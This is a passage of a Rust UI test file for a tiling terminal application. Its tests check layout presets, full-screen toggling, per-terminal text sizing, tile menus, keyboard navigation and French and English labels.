    h.get_by_label("Diviser l'actif, en bas").click();
    steps(&mut h, 3);
    let b = h.state().world.focused.clone().unwrap();
    assert!(matches!(b2a_tiles(&h, &project).root, Some(Node::Split { dir: Dir::Column, .. })), "below");
    open(&mut h);
    h.get_by_label("Diviser l'actif, à droite").click();
    steps(&mut h, 3);
    let c = h.state().world.focused.clone().unwrap();
    assert!(screen_of(&h, &c).min.x > screen_of(&h, &b).max.x - 1.0 && close_enough(screen_of(&h, &c).min.y, screen_of(&h, &b).min.y), "right of the active one");
    open(&mut h);
    h.get_by_label("Nouvel onglet dans l'actif").click();
    steps(&mut h, 3);
    let d = h.state().world.focused.clone().unwrap();
    assert_eq!(b2a_tiles(&h, &project).layout(h.state().room()).leaf_of(&d).map(|l| l.tabs.clone()), Some(vec![c.clone(), d.clone()]));
    open(&mut h);
    h.get_by_label("Choisir où…").click();
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place() && h.query_by_label("En onglet ici").is_some(), "the zones, whatever the setting");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert_eq!(b2a_tiles(&h, &project).cards().len(), 4);
    let _ = a;
}

#[test]
fn the_layout_menu_applies_presets_evens_sizes_and_opens_the_settings() {
    use tcanvas::features::tiles::{Dir, Preset, grid, tree::chain};
    let dir = temp_dir("b2a-layout");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api"]);
    // Under two terminals: the menu opens, its presets and "Even all sizes" are disabled, the
    // settings are still in reach.
    h.get_by_label("Disposition des terminaux").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Il faut au moins deux terminaux pour les disposer").is_some(), "the menu says why");
    for entry in ["Colonnes", "Grille", "Égaliser toutes les tailles"] {
        assert!(disabled(&h.get_by_label(entry)), "{entry}: nothing to arrange");
    }
    assert!(!disabled(&h.get_by_label("Réglages de disposition…")));
    let alone = b2a_tiles(&h, &project);
    h.get_by_label("Colonnes").click();
    steps(&mut h, 3);
    assert_eq!(b2a_tiles(&h, &project), alone, "a disabled row does nothing");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    let mut ids = ids;
    for name in ["web", "db"] {
        let id = new_terminal(&mut h);
        h.state_mut().dispatch(vec![Event::RenameCard(id.clone(), Some(name.into()))]);
        ids.push(id);
    }
    steps(&mut h, 2);
    let order = b2a_tiles(&h, &project).cards();
    let pick = |h: &mut Harness<'_, App>, entry: &str| {
        h.get_by_label("Disposition des terminaux").click();
        steps(h, 3);
        assert!(h.query_by_label("Disposer les 3 terminaux").is_some());
        h.get_by_label(entry).click();
        steps(h, 3);
        assert!(h.query_by_label(entry).is_none(), "the menu closes");
    };
    pick(&mut h, "Colonnes");
    assert_eq!(b2a_tiles(&h, &project).root, chain(&order, Dir::Row));
    pick(&mut h, "Grille");
    assert_eq!(b2a_tiles(&h, &project).root, grid(&order));
    pick(&mut h, "Principal en haut");
    assert_eq!(b2a_tiles(&h, &project).root, Preset::MainOnTop.build(&order));
    pick(&mut h, "Rangées");
    assert_eq!(b2a_tiles(&h, &project).root, Preset::Rows.build(&order));
    pick(&mut h, "Principal + pile");
    assert_eq!(b2a_tiles(&h, &project).root, Preset::MainStack.build(&order));
    let mut even = Preset::MainStack.build(&order);
    if let Some(tcanvas::features::tiles::Node::Split { ratio, .. }) = &mut even {
        *ratio = 0.5;
    }
    h.state_mut().world.tiles_mut(&project).unwrap().set_ratio(&[], 0.7);
    pick(&mut h, "Égaliser toutes les tailles");
    assert_eq!(b2a_tiles(&h, &project).root, even, "the main one and the stack: half each");
    pick(&mut h, "Réglages de disposition…");
    assert!(h.state().settings_open());
    steps(&mut h, 2);
    assert_eq!(h.get_all_by_label("Disposition").count(), 2, "opens on its section: the row and the title");
    h.get_by_label("Où va un nouveau terminal");
}

#[test]
fn the_layout_button_sits_before_terminal_and_names_itself_in_english() {
    let dir = temp_dir("b2a-layout-en");
    let mut h = harness_in(&dir, Lang::En);
    b2a_scene(&mut h, &["api", "web"]);
    let (layout, terminal) = (widget_rect(&h, "Layout of the terminals"), widget_rect(&h, "Terminal"));
    assert!(layout.max.x <= terminal.min.x && header_rect(&h).contains_rect(layout), "{layout:?} {terminal:?}");
    h.get_by_label("Layout of the terminals").click();
    steps(&mut h, 3);
    for entry in ["Arrange the 2 terminals", "Main + stack", "Columns", "Rows", "Grid", "Main on top", "Even all sizes", "Layout settings…"] {
        assert!(h.query_by_label(entry).is_some(), "{entry}");
    }
    // A narrow window: it keeps its icon, still before the terminal button.
    h.key_press(Key::Escape);
    h.set_size(Vec2::new(760.0, 700.0));
    steps(&mut h, 3);
    let (layout, terminal) = (widget_rect(&h, "Layout of the terminals"), widget_rect(&h, "Terminal"));
    assert!(layout.max.x <= terminal.min.x, "{layout:?}");
}

// --- Full screen, text sizes, the tile menu and the arrows (tiles, phase B2) -------------------

/// A wide and high window, the smallest tile small, and terminals named `names` made from the
/// header's button: each splits the last one (60/40).
fn b2b_scene(h: &mut Harness<'_, App>, names: &[&str]) -> (String, Vec<String>) {
    let project = tiles_scene(h);
    h.set_size(Vec2::new(2200.0, 1300.0));
    let mut settings = h.state().world.settings.clone();
    settings.min_tile = tcanvas::features::settings::MinTile::Small;
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    steps(h, 2);
    let mut ids = Vec::new();
    for name in names {
        let id = new_terminal(h);
        h.state_mut().dispatch(vec![Event::RenameCard(id.clone(), Some((*name).into()))]);
        ids.push(id);
    }
    steps(h, 2);
    (project, ids)
}

fn b2b_tiles(h: &Harness<'_, App>, project: &str) -> tcanvas::features::tiles::Tiles {
    h.state().world.project(project).unwrap().tiles.clone()
}

/// A point of the card's title bar, on its title.
fn b2b_title(h: &Harness<'_, App>, id: &str) -> Pos2 {
    let r = screen_of(h, id);
    pos2(r.min.x + 40.0, r.min.y + tcanvas::features::terminal_card::TITLE_H / 2.0)
}

fn b2b_double_click(h: &mut Harness<'_, App>, p: Pos2) {
    h.hover_at(p);
    // Long enough after any earlier click: it would make this one a second click.
    steps(h, 30);
    for _ in 0..2 {
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(h, 3);
}

fn b2b_ctrl_wheel(h: &mut Harness<'_, App>, at: Pos2, notches: f32, modifiers: Modifiers) {
    h.hover_at(at);
    h.step();
    h.event(egui::Event::MouseWheel { unit: egui::MouseWheelUnit::Line, delta: Vec2::new(0.0, notches), modifiers, phase: egui::TouchPhase::Move, source: egui::MouseWheelSource::Wheel });
    steps(h, 2);
}

/// Opens the card's menu and picks `entry`.
fn b2b_menu(h: &mut Harness<'_, App>, id: &str, entry: &str) {
    let at = b2b_title(h, id);
    right_click_at(h, at);
    h.get_by_label(entry).click();
    steps(h, 3);
}

#[test]
fn full_screen_by_button_double_click_and_shortcut_then_back_to_the_same_layout() {
    let dir = temp_dir("b2b-full-screen");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    let before = (screens(&h), b2b_tiles(&h, &project).root);
    let whole = h.state().room().shrink(8.0);

    h.get_by_label("Plein écran api").click();
    steps(&mut h, 3);
    assert_eq!(screen_of(&h, &a), whole, "alone over the whole room");
    assert!(h.state().world.card(&b).unwrap().screen.is_none(), "the other one is not drawn");
    assert!(h.query_by_label("Ligne entre api et web").is_none(), "no line between tiles");
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "it gets the keyboard");
    assert!(h.query_by_label("Plein écran : api").is_some(), "the header says so");
    assert!(h.query_by_label("Retour à la disposition depuis api").is_some(), "the tile's button goes back");
    h.get_by_label("Retour à la disposition").click();
    steps(&mut h, 3);
    assert_eq!((screens(&h), b2b_tiles(&h, &project).root), before, "the tiles exactly as they were");
    assert!(h.query_by_label("Retour à la disposition").is_none());

    // A double click on the title bar, there and back.
    let at = b2b_title(&h, &b);
    b2b_double_click(&mut h, at);
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(b.as_str()));
    assert_eq!(screen_of(&h, &b), whole);
    let at = b2b_title(&h, &b);
    b2b_double_click(&mut h, at);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);

    // Ctrl+Shift+Z, from the terminal that has the keyboard: it never reaches it.
    assert_eq!(h.state().world.focused.as_deref(), Some(b.as_str()));
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(b.as_str()));
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert_eq!((screens(&h), b2b_tiles(&h, &project).root), before);
    assert!(h.state().cards.written(&b).is_empty(), "nothing typed into the terminal");
}

#[test]
fn full_screen_closes_the_drawer_which_can_be_reopened_without_leaving_it() {
    let dir = temp_dir("fs-drawer");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let b = ids[1].clone();
    let drawer = |h: &Harness<'_, App>| (h.state().world.changes_open, h.state().world.tasks_open);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert_eq!(drawer(&h), (false, true), "Tasks open");
    h.get_by_label("Plein écran web").click();
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(b.as_str()));
    assert_eq!(drawer(&h), (false, false), "full screen closes the drawer");
    // Reopened while full screen: full screen stays.
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert_eq!(drawer(&h), (false, true));
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(b.as_str()), "still full screen");
    // Leaving full screen leaves the drawer as it is.
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);
    assert_eq!(drawer(&h), (false, true), "left open");
    // By the shortcut too.
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert_eq!(drawer(&h), (false, false), "closed by Ctrl+Shift+Z");
    // With the setting off, the drawer is left alone.
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    let mut settings = h.state().world.settings.clone();
    settings.close_drawer_in_full_screen = false;
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(b.as_str()));
    assert_eq!(drawer(&h), (false, true), "left open with the setting off");
}

#[test]
fn full_screen_moves_with_deliberate_navigation_only_and_closing_leaves_it() {
    let dir = temp_dir("b2b-follow");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web", "db"]);
    let (a, b, c) = (ids[0].clone(), ids[1].clone(), ids[2].clone());
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(a.clone())]);
    steps(&mut h, 2);
    let fs = |h: &Harness<'_, App>| b2b_tiles(h, &project).full_screen;

    // A terminal starts waiting: nothing moves.
    set_status(&mut h, &b, TermStatus::WaitingInput);
    steps(&mut h, 3);
    assert_eq!(fs(&h).as_deref(), Some(a.as_str()), "a status never changes full screen");
    // Going to it from "Your turn" does.
    ctrl_shift(&h, Key::J);
    steps(&mut h, 3);
    assert_eq!(fs(&h).as_deref(), Some(b.as_str()), "Ctrl+Shift+J takes full screen along");
    assert_eq!(screen_of(&h, &b), h.state().room().shrink(8.0));
    // The "Go to" palette.
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    h.event(egui::Event::Text("db".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(fs(&h).as_deref(), Some(c.as_str()), "the palette too");
    // Any other slice going to a terminal (the rail, a toast, a reply).
    h.state_mut().dispatch(vec![Event::GoToCard(a.clone())]);
    steps(&mut h, 2);
    assert_eq!(fs(&h).as_deref(), Some(a.as_str()));
    h.state_mut().dispatch(vec![Event::ShowCard(c.clone())]);
    steps(&mut h, 2);
    assert_eq!(fs(&h).as_deref(), Some(c.as_str()));

    // Closed: back to the tiles, without it.
    h.state_mut().dispatch(vec![Event::RemoveCard(c.clone())]);
    steps(&mut h, 2);
    assert_eq!(fs(&h), None);
    assert!(screen_of(&h, &a).width() < h.state().room().width() - 100.0 && h.state().world.card(&b).unwrap().screen.is_some(), "both tiles shown");
}

#[test]
fn full_screen_text_grows_only_with_its_setting_off_by_default() {
    let dir = temp_dir("b2b-larger");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let b = ids[1].clone();
    let tile = screen_of(&h, &b).width();
    h.get_by_label("Plein écran web").click();
    steps(&mut h, 3);
    let tiles = b2b_tiles(&h, &project);
    let scale = |h: &Harness<'_, App>| tcanvas::features::terminal_card::text_scale(&b2b_tiles(h, &project), &b, h.state().world.settings.larger_text_in_full_screen);
    // By default full screen keeps the terminal's own text size (the factor is measured all the same).
    assert!(!h.state().world.settings.larger_text_in_full_screen);
    assert_eq!(scale(&h), 1.0, "unchanged by default");
    let mut settings = h.state().world.settings.clone();
    settings.larger_text_in_full_screen = true;
    h.state_mut().dispatch(vec![Event::SetSettings(settings.clone())]);
    steps(&mut h, 2);
    let expected = ((h.state().room().width() - 8.0) / (tile + 8.0)).clamp(1.0, 1.8);
    assert!((tiles.full_screen_factor - expected).abs() < 0.02 && tiles.full_screen_factor > 1.0, "{} {expected}", tiles.full_screen_factor);
    assert!(scale(&h) > 1.0);

    // The setting unticked while full screen: as in its tile, at once; ticked again, larger again.
    settings.larger_text_in_full_screen = false;
    h.state_mut().dispatch(vec![Event::SetSettings(settings.clone())]);
    steps(&mut h, 2);
    assert_eq!((b2b_tiles(&h, &project).full_screen.as_deref(), scale(&h)), (Some(b.as_str()), 1.0));
    settings.larger_text_in_full_screen = true;
    h.state_mut().dispatch(vec![Event::SetSettings(settings.clone())]);
    assert!(scale(&h) > 1.0);
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 2);
    assert_eq!(scale(&h), 1.0, "back to its size in its tile");
}

#[test]
fn ctrl_wheel_sizes_the_text_of_the_terminal_under_the_pointer_and_it_is_kept() {
    let dir = temp_dir("b2b-wheel");
    let (a, b);
    {
        let mut h = harness(&dir);
        let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
        (a, b) = (ids[0].clone(), ids[1].clone());
        // A terminal with a grid (canned output): it follows the text size.
        let app = h.state_mut();
        app.cards.show_canned(&app.world, &a, b"$ ");
        steps(&mut h, 2);
        let (cols, rows) = h.state().cards.grid_of(&a).expect("a grid");
        let at = screen_of(&h, &a).center();
        b2b_ctrl_wheel(&mut h, at, 1.0, Modifiers::CTRL);
        assert_eq!(b2b_tiles(&h, &project).text_size(&a), 110);
        assert!(h.query_by_label("Taille du texte 110 %").is_some(), "the title bar shows it");
        b2b_ctrl_wheel(&mut h, at, -3.0, Modifiers::CTRL);
        assert_eq!(b2b_tiles(&h, &project).text_size(&a), 80);
        assert!(h.query_by_label("Taille du texte 80 %").is_some());
        assert_eq!(b2b_tiles(&h, &project).text_size(&b), 100, "only the one under the pointer");
        assert!(h.query_by_label_contains("Taille du texte").is_some_and(|n| n.rect().min.x < screen_of(&h, &b).min.x), "no chip at 100 %");
        // Without Ctrl, the wheel scrolls the terminal: the size stays.
        b2b_ctrl_wheel(&mut h, at, 2.0, Modifiers::NONE);
        assert_eq!(b2b_tiles(&h, &project).text_size(&a), 80);
        // The grid follows: smaller text, more columns and rows in the same tile.
        let (cols80, rows80) = h.state().cards.grid_of(&a).unwrap();
        assert!(cols80 > cols && rows80 > rows, "{cols}x{rows} -> {cols80}x{rows80}");
        h.state_mut().save_now();
    }
    let mut h = harness(&dir);
    steps(&mut h, 2);
    let tiles = &h.state().world.projects[0].tiles;
    assert_eq!((tiles.text_size(&a), tiles.text_size(&b)), (80, 100), "kept after a restart");
}

#[test]
fn the_tile_menu_splits_sizes_the_text_and_goes_full_screen() {
    let dir = temp_dir("b2b-menu");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    let whole = screen_of(&h, &a);

    b2b_menu(&mut h, &a, "Diviser à droite");
    let right = h.state().world.focused.clone().expect("the new terminal has the keyboard");
    assert_ne!(right, a);
    let (ra, rr) = (screen_of(&h, &a), screen_of(&h, &right));
    assert!(rr.min.x > ra.max.x && close_enough(ra.height(), whole.height()), "on its right: {ra:?} {rr:?}");
    assert!(close_enough(ra.width() + 8.0, 0.6 * (whole.width() + 8.0)), "it keeps 60 %: {ra:?}");

    b2b_menu(&mut h, &a, "Diviser en bas");
    let below = h.state().world.focused.clone().unwrap();
    let (ra2, rb) = (screen_of(&h, &a), screen_of(&h, &below));
    assert!(rb.min.y > ra2.max.y && close_enough(rb.min.x, ra.min.x) && close_enough(rb.width(), ra.width()), "under it: {ra2:?} {rb:?}");
    assert_eq!(screen_of(&h, &right), rr, "the other one does not move");
    assert_eq!(b2b_tiles(&h, &project).cards(), [a.clone(), below.clone(), right.clone()]);

    b2b_menu(&mut h, &a, "Texte plus grand");
    b2b_menu(&mut h, &a, "Texte plus grand");
    assert_eq!(b2b_tiles(&h, &project).text_size(&a), 120);
    b2b_menu(&mut h, &a, "Texte plus petit");
    assert_eq!(b2b_tiles(&h, &project).text_size(&a), 110);
    b2b_menu(&mut h, &a, "Taille de texte normale");
    assert_eq!(b2b_tiles(&h, &project).text_size(&a), 100);

    b2b_menu(&mut h, &a, "Plein écran");
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(a.as_str()));
    // Checked while full screen: picked again, back to the layout.
    b2b_menu(&mut h, &a, "Plein écran");
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);
    // The card's own entries are still there.
    let at = b2b_title(&h, &a);
    right_click_at(&mut h, at);
    for entry in ["Renommer…", "Déplacer vers"] {
        assert!(h.query_by_label(entry).is_some(), "{entry}");
    }
}

#[test]
fn ctrl_shift_arrows_go_to_the_next_tile_and_alt_swaps_with_it() {
    let dir = temp_dir("b2b-arrows");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    let (left, right) = (screen_of(&h, &a), screen_of(&h, &b));
    assert_eq!(h.state().world.focused.as_deref(), Some(b.as_str()));
    h.key_press_modifiers(Modifiers::CTRL | Modifiers::SHIFT, Key::ArrowLeft);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "the keyboard goes left");
    h.key_press_modifiers(Modifiers::CTRL | Modifiers::SHIFT, Key::ArrowLeft);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "nothing further left");
    h.key_press_modifiers(Modifiers::CTRL | Modifiers::SHIFT | Modifiers::ALT, Key::ArrowRight);
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).cards(), [b.clone(), a.clone()], "swapped");
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "the keyboard stays with it");
    assert_eq!((screen_of(&h, &b).min.x, screen_of(&h, &a).min.x), (left.min.x, right.min.x), "each in the other's tile");
    assert!(h.state().cards.written(&a).is_empty() && h.state().cards.written(&b).is_empty(), "no arrow reached a terminal");
}

#[test]
fn the_header_keeps_back_to_layout_in_reach_when_narrow() {
    let dir = temp_dir("b2b-header");
    let mut h = harness(&dir);
    let (_, ids) = b2b_scene(&mut h, &["a-long-terminal-name"]);
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(ids[0].clone())]);
    steps(&mut h, 3);
    let label = "Plein écran : a-long-terminal-name";
    assert!(h.query_by_label(label).is_some(), "wide: the label, whole");
    let wide = widget_rect(&h, "Retour à la disposition").width();
    for width in [1300.0, 1100.0, 900.0, 700.0, 600.0] {
        h.set_size(Vec2::new(width, 900.0));
        steps(&mut h, 3);
        let header = header_rect(&h);
        let back = widget_rect(&h, "Retour à la disposition");
        let terminal = widget_rect(&h, "Terminal");
        assert!(header.contains_rect(back) && back.max.x <= terminal.min.x, "{width}: {back:?} {terminal:?}");
        // The Layout button, while it is there, sits between them.
        if let Some(layout) = h.query_by_label("Disposition des terminaux").map(|n| n.rect()) {
            assert!(back.max.x <= layout.min.x && layout.max.x <= terminal.min.x, "{width}: {back:?} {layout:?} {terminal:?}");
        }
        let title = widget_rect(&h, &project_title("api"));
        assert!(title.max.x < back.min.x, "{width}: nothing overlaps");
        if let Some(l) = h.query_by_label(label) {
            assert!(l.rect().min.x > title.max.x && l.rect().max.x <= back.min.x, "{width}: {:?}", l.rect());
        }
    }
    assert!(h.query_by_label(label).is_none(), "narrow: the label went");
    assert!(widget_rect(&h, "Retour à la disposition").width() < wide, "its shortcut went before");
}

#[test]
fn full_screen_in_english() {
    let dir = temp_dir("b2b-english");
    let mut h = harness_in(&dir, Lang::En);
    let (_, ids) = b2b_scene(&mut h, &["api"]);
    h.get_by_label("Full screen api").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Full screen: api").is_some() && h.query_by_label("Back to layout from api").is_some());
    let at = b2b_title(&h, &ids[0]);
    right_click_at(&mut h, at);
    for entry in ["Split right", "Split down", "Full screen", "Larger text", "Smaller text", "Normal text size"] {
        assert!(h.query_all_by_label(entry).next().is_some(), "{entry}");
    }
}

#[test]
fn a_held_ctrl_shift_z_toggles_full_screen_once() {
    let dir = temp_dir("b2b-held");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let key = |pressed| egui::Event::Key { key: Key::Z, physical_key: Some(Key::Z), pressed, repeat: false, modifiers: Modifiers::CTRL | Modifiers::SHIFT };
    for _ in 0..4 {
        h.event(key(true));
        h.step();
    }
    h.event(key(false));
    steps(&mut h, 2);
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(ids[1].as_str()), "once, whatever the repeats");
}

#[test]
fn splitting_a_full_screen_terminal_shows_the_split() {
    let dir = temp_dir("b2b-split-full");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(a.clone())]);
    steps(&mut h, 2);
    b2b_menu(&mut h, &a, "Diviser à droite");
    let new = h.state().world.focused.clone().unwrap();
    assert_ne!(new, a);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None, "out of full screen");
    assert!(screen_of(&h, &new).min.x > screen_of(&h, &a).max.x, "both in sight, side by side");
}

#[test]
fn a_split_that_would_be_too_small_becomes_a_tab() {
    let dir = temp_dir("b2b-split-tab");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    let mut settings = h.state().world.settings.clone();
    settings.min_tile = tcanvas::features::settings::MinTile::Large;
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    h.set_size(Vec2::new(1400.0, 900.0));
    steps(&mut h, 2);
    let a = ids[0].clone();
    b2b_menu(&mut h, &a, "Diviser en bas");
    let new = h.state().world.focused.clone().unwrap();
    let tiles = b2b_tiles(&h, &project);
    assert_eq!(tiles.layout(h.state().room()).leaves.len(), 1, "one tile, two tabs");
    assert_eq!(screen_of(&h, &new), h.state().room().shrink(8.0), "the new one shown");
}

#[test]
fn a_terminal_moved_to_another_project_keeps_its_text_size() {
    let dir = temp_dir("b2b-move-size");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    h.state_mut().dispatch(vec![Event::TextSize(a.clone(), tcanvas::features::tiles::TextChange::Larger)]);
    let other = add_project(&mut h, "web", Rect::from_min_size(pos2(5000.0, 0.0), Vec2::new(500.0, 300.0)));
    h.state_mut().dispatch(vec![Event::AssignCard { card: a.clone(), project: other.clone() }]);
    steps(&mut h, 2);
    assert!(!b2b_tiles(&h, &project).contains(&a));
    assert_eq!(b2b_tiles(&h, &other).text_size(&a), 110);
}

#[test]
fn two_clicks_on_two_title_bars_are_not_a_double_click() {
    let dir = temp_dir("b2b-two-titles");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let (pa, pb) = (b2b_title(&h, &ids[0]), b2b_title(&h, &ids[1]));
    steps(&mut h, 30);
    for p in [pa, pb] {
        h.hover_at(p);
        h.step();
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(&mut h, 2);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);
    assert_eq!(h.state().world.focused.as_deref(), Some(ids[1].as_str()), "a plain click");
}

#[test]
fn full_screen_buttons_are_told_apart_for_terminals_of_the_same_name() {
    let dir = temp_dir("b2b-same-name");
    let mut h = harness(&dir);
    b2b_scene(&mut h, &["api", "api"]);
    assert!(h.query_by_label("Plein écran api (1)").is_some() && h.query_by_label("Plein écran api (2)").is_some());
}

// --- Final fixes of the tiles: full screen and new terminals, Escape, the Layout menu, tabs ------

/// The arrow of Terminal, opened for the open project `api`.
fn arrow_menu(h: &mut Harness<'_, App>) {
    h.get_by_label("Commandes du projet api").click();
    steps(h, 3);
}

#[test]
fn a_terminal_made_by_hand_in_full_screen_goes_back_to_the_layout_to_show_it() {
    let dir = temp_dir("fix-hand-full");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(a.clone())]);
    steps(&mut h, 2);
    // The arrow's "split right": next to the terminal that was full screen, both in sight.
    arrow_menu(&mut h);
    h.get_by_label("Diviser l'actif, à droite").click();
    steps(&mut h, 3);
    let c = h.state().world.focused.clone().expect("the new one has the keyboard");
    assert!(c != a && c != b);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None, "out of full screen");
    let (ra, rb, rc) = (screen_of(&h, &a), screen_of(&h, &b), screen_of(&h, &c));
    assert!(rc.min.x > ra.max.x && rc.max.x < rb.min.x, "between the full screen one and its neighbor: {ra:?} {rc:?} {rb:?}");
    // The header's Terminal (the placement setting), from full screen too.
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(c.clone())]);
    steps(&mut h, 2);
    let d = new_terminal(&mut h);
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);
    assert!(h.state().world.card(&a).unwrap().screen.is_some() && h.state().world.card(&d).unwrap().screen.is_some(), "the layout, with the new one");
    // Ctrl+Shift+N and a new tab in the active one as well.
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(d.clone())]);
    steps(&mut h, 2);
    arrow_menu(&mut h);
    h.get_by_label("Nouvel onglet dans l'actif").click();
    steps(&mut h, 3);
    let e = h.state().world.focused.clone().unwrap();
    assert_eq!(b2b_tiles(&h, &project).full_screen, None);
    assert_eq!(b2b_tiles(&h, &project).layout(h.state().room()).leaf_of(&e).map(|l| l.tabs.clone()), Some(vec![d.clone(), e.clone()]), "a tab of the one that was full screen");
}

#[test]
fn a_zone_picked_in_full_screen_shows_the_layout() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("fix-ask-full");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let a = ids[0].clone();
    h.state_mut().world.settings.placement = Placement::Ask;
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(a.clone())]);
    steps(&mut h, 2);
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    assert_eq!(b2b_tiles(&h, &project).full_screen.as_deref(), Some(a.as_str()), "still full screen while the zones wait");
    h.get_by_label("En dessous").click();
    steps(&mut h, 3);
    let c = h.state().world.focused.clone().expect("created, with the keyboard");
    assert_eq!(b2b_tiles(&h, &project).full_screen, None, "back to the layout");
    let (ra, rc) = (screen_of(&h, &a), screen_of(&h, &c));
    assert!(rc.min.y > ra.max.y && close_enough(rc.min.x, ra.min.x), "under the one that was full screen: {ra:?} {rc:?}");
    assert!(h.state().world.card(&ids[1]).unwrap().screen.is_some(), "the others in sight");
}

#[test]
fn a_terminal_opening_by_itself_in_full_screen_keeps_full_screen_and_the_keyboard() {
    let dir = temp_dir("fix-self-full");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    let a = ids[0].clone();
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(a.clone())]);
    steps(&mut h, 2);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()));
    let whole = h.state().room().shrink(8.0);
    // A worktree's terminal, ready: placed in the layout, behind.
    h.state_mut().dispatch(vec![Event::NewCard { project: Some(project.clone()), command: Some("claude".into()), setup: None, cwd: Some("/home/me/api-fix".into()) }]);
    steps(&mut h, 3);
    let tiles = b2b_tiles(&h, &project);
    assert_eq!(tiles.cards().len(), 3, "in the tree");
    assert_eq!(tiles.full_screen.as_deref(), Some(a.as_str()), "full screen untouched");
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "the keyboard stays with it");
    assert_eq!(screen_of(&h, &a), whole);
    assert!(tiles.shows(&a), "still the one in view");
    // Back to the layout: the new one is there, and the one that was full screen shows in its tile.
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    let new = b2b_tiles(&h, &project).cards().into_iter().find(|c| !ids.contains(c)).unwrap();
    assert!(h.state().world.card(&new).unwrap().screen.is_some() && h.state().world.card(&a).unwrap().screen.is_some());
}

#[test]
fn escape_cancels_the_zones_and_leaves_the_reply_open() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("fix-escape-zones-reply");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    h.state_mut().world.settings.placement = Placement::Ask;
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    h.event(egui::Event::Text("draft".into()));
    steps(&mut h, 2);
